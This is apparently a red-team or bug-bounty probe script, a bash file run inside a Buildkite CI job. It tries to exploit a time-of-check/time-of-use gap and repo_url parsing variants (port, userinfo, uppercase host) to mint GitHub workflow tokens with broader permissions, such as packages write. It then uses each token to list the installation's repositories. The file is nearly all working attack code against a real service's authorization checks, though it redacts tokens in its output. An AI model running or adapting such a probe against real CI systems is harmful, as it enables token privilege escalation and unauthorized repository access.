#!/usr/bin/env bash
# Hosted-agent probe #4: policy-at-build-commit (TOCTOU) + repo_url parse variants.
set -u
EP="${BUILDKITE_AGENT_ENDPOINT:-https://agent-edge.buildkite.com/v3}"
J="$BUILDKITE_JOB_ID"
T="$BUILDKITE_AGENT_ACCESS_TOKEN"
echo "RT-HOSTED4 job=$J agent=$BUILDKITE_AGENT_ID build_commit=$BUILDKITE_COMMIT"
redact() { sed -E 's/("?(token|access_token)"?[[:space:]]*:[[:space:]]*")[^"]*"/\1<redacted>/g'; }
reach() {
  local label="$1" tk="$2" gc
  [ -z "$tk" ] && { echo "REACH[$label] no-token"; return; }
  gc=$(curl -sS -m 20 -o /tmp/gh.body -w '%{http_code}' "https://api.github.com/installation/repositories?per_page=100" -H "Authorization: Bearer $tk" -H 'Accept: application/vnd.github+json')
  echo "REACH[$label][install-repos] http=$gc $(jq -c '{total_count,repos:[.repositories[]?.full_name]}' /tmp/gh.body 2>/dev/null | head -c 300)"
}
mint() {
  local label="$1" body="$2" code tk
  code=$(curl -sS -m 30 -o /tmp/rt.body -w '%{http_code}' -X POST "$EP/jobs/$J/github_workflow_access_token" \
    -H "Authorization: Token $T" -H 'Accept: application/json' -H 'Content-Type: application/json' -H 'User-Agent: buildkite-agent/api' --data "$body")
  echo "== $label http=$code"
  redact < /tmp/rt.body | head -c 700; echo
  tk=$(jq -r '.token // empty' /tmp/rt.body 2>/dev/null)
  [ -n "$tk" ] && [ "$tk" != "null" ] && reach "$label" "$tk"
}
echo "sleeping to let main move ahead of the build commit..."
sleep 60
echo "===== POLICY AT BUILD COMMIT (broad2.yml: packages read at build commit, write on main HEAD) ====="
mint M1-broad2-packages-read '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"broad2.yml","permissions":{"packages":"read"}}'
mint M2-broad2-packages-write '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"broad2.yml","permissions":{"packages":"write"}}'
mint M3-probe-packages-write '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"packages":"write"}}'
echo "===== REPO_URL PARSE VARIANTS ====="
mint P1-port '{"repo_url":"https://github.com:443/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint P2-userinfo '{"repo_url":"https://ugbodagadave@github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint P3-uppercase-host '{"repo_url":"https://GITHUB.COM/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"contents":"read"}}'
echo "===== DONE ====="
rm -f /tmp/rt.body /tmp/gh.body
